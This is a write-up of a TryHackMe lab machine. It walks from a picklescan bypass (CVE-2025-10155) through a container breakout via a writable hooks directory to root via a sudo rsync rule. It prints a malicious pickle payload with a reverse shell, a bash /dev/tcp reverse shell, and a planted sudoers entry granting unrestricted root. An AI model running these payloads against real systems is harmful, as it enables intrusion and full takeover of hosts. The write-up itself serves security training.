# DotwutModelForge — TryHackMe Writeup

A walkthrough of **DotwutModelForge**, a medium-difficulty Linux machine on TryHackMe. The box chains an insecure pickle-based model deserialization vulnerability (CVE-2025-10155) for initial code execution inside a container, abuse of a writable shared registry hooks directory to break out onto the host, and a misconfigured `sudo` rsync rule to escalate to root — three flags in total, from web to root.

---

## Table of Contents

- [Machine Information](#machine-information)
- [Scenario](#scenario)
- [Reconnaissance](#reconnaissance)
  - [Full Port Scan](#full-port-scan)
  - [Service and Version Detection](#service-and-version-detection)
- [Enumeration](#enumeration)
  - [ModelForge Registry Console](#modelforge-registry-console)
  - [Identifying the Vulnerable Component](#identifying-the-vulnerable-component)
- [Initial Foothold](#initial-foothold)
  - [Exploiting CVE-2025-10155](#exploiting-cve-2025-10155)
  - [Catching the Reverse Shell](#catching-the-reverse-shell)
  - [Flag One](#flag-one)
- [Container Breakout](#container-breakout)
  - [Discovering the Shared Registry Hooks](#discovering-the-shared-registry-hooks)
  - [Host-Level Shell](#host-level-shell)
  - [Flag Two](#flag-two)
- [Privilege Escalation](#privilege-escalation)
  - [Abusing a Misconfigured rsync Sudo Rule](#abusing-a-misconfigured-rsync-sudo-rule)
  - [Root Shell and Flag Three](#root-shell-and-flag-three)
- [Summary](#summary)

---

## Machine Information

| Property | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Medium |
| OS | Linux |
| Target IP | `10.49.154.239` |
| Hostname | `modelforge` |

---

## Scenario

ModelForge is described as dotwut's internal model registry: a platform where teams publish trained models that are then served to a shared inference pool. The registry console exposes assistants to chat with, a panel for publishing models, and a list of recently published models. The objective was to explore the platform, publish a model, and identify what the platform trusted more than it should — ultimately capturing three flags across the path from initial web access to root.

---

## Reconnaissance

### Full Port Scan

An initial all-port Nmap scan was run against the target to identify open services.

```text
Nmap scan report for ip-10-49-154-239.ap-south-1.compute.internal (10.49.154.239)
Host is up, received echo-reply ttl 64 (0.0054s latency).
Scanned at 2026-11-30 02:58:53 UTC for 4s
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 63
```

### Service and Version Detection

A follow-up scan with service and version detection was run to fingerprint each open port.

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
| ssh-hostkey:
|   256 60:e2:61:44:c4:99:af:63:c7:0b:6b:ac:5f:2f:1d:6e (ECDSA)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOuAsA5cY/Sw6/Zk50VThlmS5C1hVHyENxB1W1d4vUdm
80/tcp open  http    syn-ack ttl 63 uvicorn
|_http-title: dotwut's ModelForge — Model Registry
|_http-server-header: uvicorn
| http-robots.txt: 4 disallowed entries
|_/api/ /internal/ /registry/ /admin/
| http-methods:
|_  Supported Methods: GET
```

Key findings:

- **SSH** — `OpenSSH 9.2p1` on Debian 12, not pursued further.
- **HTTP** — a `uvicorn`-served FastAPI application titled "dotwut's ModelForge — Model Registry", with `robots.txt` disclosing several disallowed paths: `/api/`, `/internal/`, `/registry/`, and `/admin/`.

---

## Enumeration

### ModelForge Registry Console

Burp Suite was used while browsing the registry console, which was the only substantial attack surface on the box. The application offered chat-based assistants, a model-publishing panel, and a listing of recently published models.

### Identifying the Vulnerable Component

Reviewing the page source revealed an HTML comment disclosing the exact dependency versions pinned in the staging build, along with a developer note flagging an outstanding security advisory:

```html
<!--
  ModelForge staging build 1.4.2
  deps pinned: fastapi 0.115.6 | picklescan 0.0.30 | joblib 1.4.2
  TODO(dotwut): bump scanner before GA - the pinned rev has that open advisory
-->
```

The pinned `picklescan` version matched a known vulnerability, **CVE-2025-10155**, which allows the scanner to be bypassed using the `.bin` file extension, permitting a malicious pickle payload to be uploaded and subsequently deserialized by the application.

---

## Initial Foothold

### Exploiting CVE-2025-10155

A malicious pickle file was crafted using Python's `pickle` module, embedding a reverse shell payload inside a custom class's `__reduce__` method so that deserialization would trigger code execution.

```python
import pickle

REVSHELL = "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.137.98\",4445));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"/bin/bash\")"

class Exploit:
    def __reduce__(self):
        return (exec, (REVSHELL,))

pickle.dump(Exploit(), open("rev.bin", "wb"))
```

The script was run to produce the malicious artifact:

```bash
python3 exploit_pickle.py
```

```text
ls
dot.txt  exploit_pickle.py  pickle-python-rev.py  rev.bin
```

The resulting `rev.bin` file was uploaded to the registry's model-publishing panel using the `.bin` extension to bypass the scanner, then published.

### Catching the Reverse Shell

A listener was set up locally, and publishing the malicious model triggered deserialization and code execution on the target.

```bash
nc -lvnp 4445
```

```text
listening on [any] 4445 ...
connect to [192.168.136.156] from (UNKNOWN) [10.49.154.239] 60256
7fe4382d5d1e:/srv/app$ id
uid=1500(app) gid=1500(app) groups=1500(app)
```

The shell was stabilized using a standard PTY upgrade:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

```bash
stty raw -echo
export TERM=xterm
```

### Flag One

A listing of the application directory revealed the first flag directly:

```text
7fe4382d5d1e:/srv/app$ ls
flag1.txt         registry          templates
main.py           requirements.txt
7fe4382d5d1e:/srv/app$ cat flag1.txt
```

---

## Container Breakout

### Discovering the Shared Registry Hooks

Inside the `registry` directory, a developer notes file explained a recent architectural change: model validation had been moved out of the API container and onto the host, with a validation worker watching a shared "hooks" directory for anything placed there.

```bash
cat notes.txt
```

```text
ModelForge — dev notes

Registry validation moved out of the API container (was crashing the API when
a model failed to load). The validation worker on the host now picks up
anything dropped in the shared registry hooks dir. Convenient for now — we can
drop debug scripts in there without rebuilding the container.

TODO: lock this down before GA
    — dotwut
```

A check of the container's root filesystem confirmed the current shell was inside a Docker container:

```bash
ls -lah /
```

```text
total 64K
drwxr-xr-x    1 root     root        4.0K Nov 30 02:56 .
drwxr-xr-x    1 root     root        4.0K Nov 30 02:56 ..
-rwxr-xr-x    1 root     root           0 Nov 30 02:56 .dockerenv
```

The hooks directory referenced in the notes was found to be writable by the current `app` user, providing a path to execute code on the host itself, outside the container.

### Host-Level Shell

A reverse shell script was written directly into the shared hooks directory and made executable.

```bash
nano /srv/app/registry/hooks/rev.sh
```

```bash
#!/bin/bash
/bin/bash -i >& /dev/tcp/192.168.137.98/5555 0>&1
```

A listener was started, and the host-side validation worker picked up and executed the dropped script, returning a shell on the underlying host rather than the container.

```bash
nc -lvnp 5555
```

```text
listening on [any] 5555 ...
connect to [192.168.136.156] from (UNKNOWN) [10.49.154.239] 55488
bash: cannot set terminal process group (880): Inappropriate ioctl for device
bash: no job control in this shell
modelsvc@modelforge:/$
```

### Flag Two

Navigating to the `modelsvc` user's home directory revealed the second flag.

```bash
cd /home/modelsvc
ls
```

```text
flag2.txt
```

```bash
cat flag2.txt
```

---

## Privilege Escalation

### Abusing a Misconfigured rsync Sudo Rule

With a shell as `modelsvc`, `sudo -l` was used to enumerate available privilege escalation paths.

```bash
sudo -l
```

```text
Matching Defaults entries for modelsvc on modelforge:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User modelsvc may run the following commands on modelforge:
    (root) NOPASSWD: /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

This rule allowed `modelsvc` to run `rsync` as root, synchronizing the contents of a user-writable directory (`/opt/modelforge/shared-registry/etc/`) directly into `/etc/`, with no further restriction on what that directory could contain.

The shared registry directory was confirmed to be writable:

```bash
ls /opt/modelforge/shared-registry
```

```text
hooks  notes.txt
```

A malicious `sudoers.d` entry was staged inside the source directory that `rsync` would be run against:

```bash
mkdir -p /opt/modelforge/shared-registry/etc/sudoers.d
nano /opt/modelforge/shared-registry/etc/sudoers.d/modelsvc
```

```text
modelsvc ALL=(ALL) NOPASSWD: ALL
```

The permitted `rsync` command was then run to copy this file into the real `/etc/sudoers.d/`:

```bash
sudo /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

A subsequent check of `sudo -l` confirmed the new, unrestricted rule had taken effect:

```text
sudo -l
```

```text
Matching Defaults entries for modelsvc on modelforge:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User modelsvc may run the following commands on modelforge:
    (ALL) NOPASSWD: ALL
```

### Root Shell and Flag Three

With full, unrestricted `sudo` access now granted, a root shell was obtained directly.

```bash
sudo su
```

```text
root@modelforge:/home/modelsvc#
```

The third and final flag was retrieved from the root user's home directory.

```bash
ls
```

```text
flag3.txt
```

```bash
cat flag3.txt
```

---

## Summary

| Stage | Technique |
|---|---|
| Recon | Nmap full port scan and service/version detection |
| Enumeration | Page-source review disclosing pinned dependency versions and an open advisory |
| Foothold | CVE-2025-10155 pickle deserialization bypass via `.bin` extension, model upload and publish |
| Container Breakout | Abuse of a writable shared "hooks" directory picked up by a host-side validation worker |
| Privilege Escalation | Misconfigured `sudo` rsync rule used to plant a `sudoers.d` entry granting full root access |

**Attack chain overview:**

1. The ModelForge registry console exposed a model-publishing feature backed by `picklescan` for artifact validation, with its pinned version disclosed directly in an HTML comment.
2. That pinned `picklescan` version was vulnerable to CVE-2025-10155, allowing a malicious pickle payload to bypass scanning using a `.bin` extension.
3. A crafted pickle file embedding a reverse shell via `__reduce__` was uploaded and published, triggering deserialization and code execution inside the application container, yielding the first flag.
4. Developer notes revealed that model validation had been moved to a host-side worker watching a shared, container-writable "hooks" directory.
5. A reverse shell script dropped into that directory was picked up and executed by the host-side worker, providing a shell on the underlying host and the second flag.
6. A `sudo` rule permitting passwordless `rsync` from a writable shared directory into `/etc/` was abused to plant a malicious `sudoers.d` file, granting the low-privileged user unrestricted `sudo` access.
7. The newly granted `sudo` rights were used to obtain a root shell and retrieve the third and final flag.

---

# Jai Shri Ram
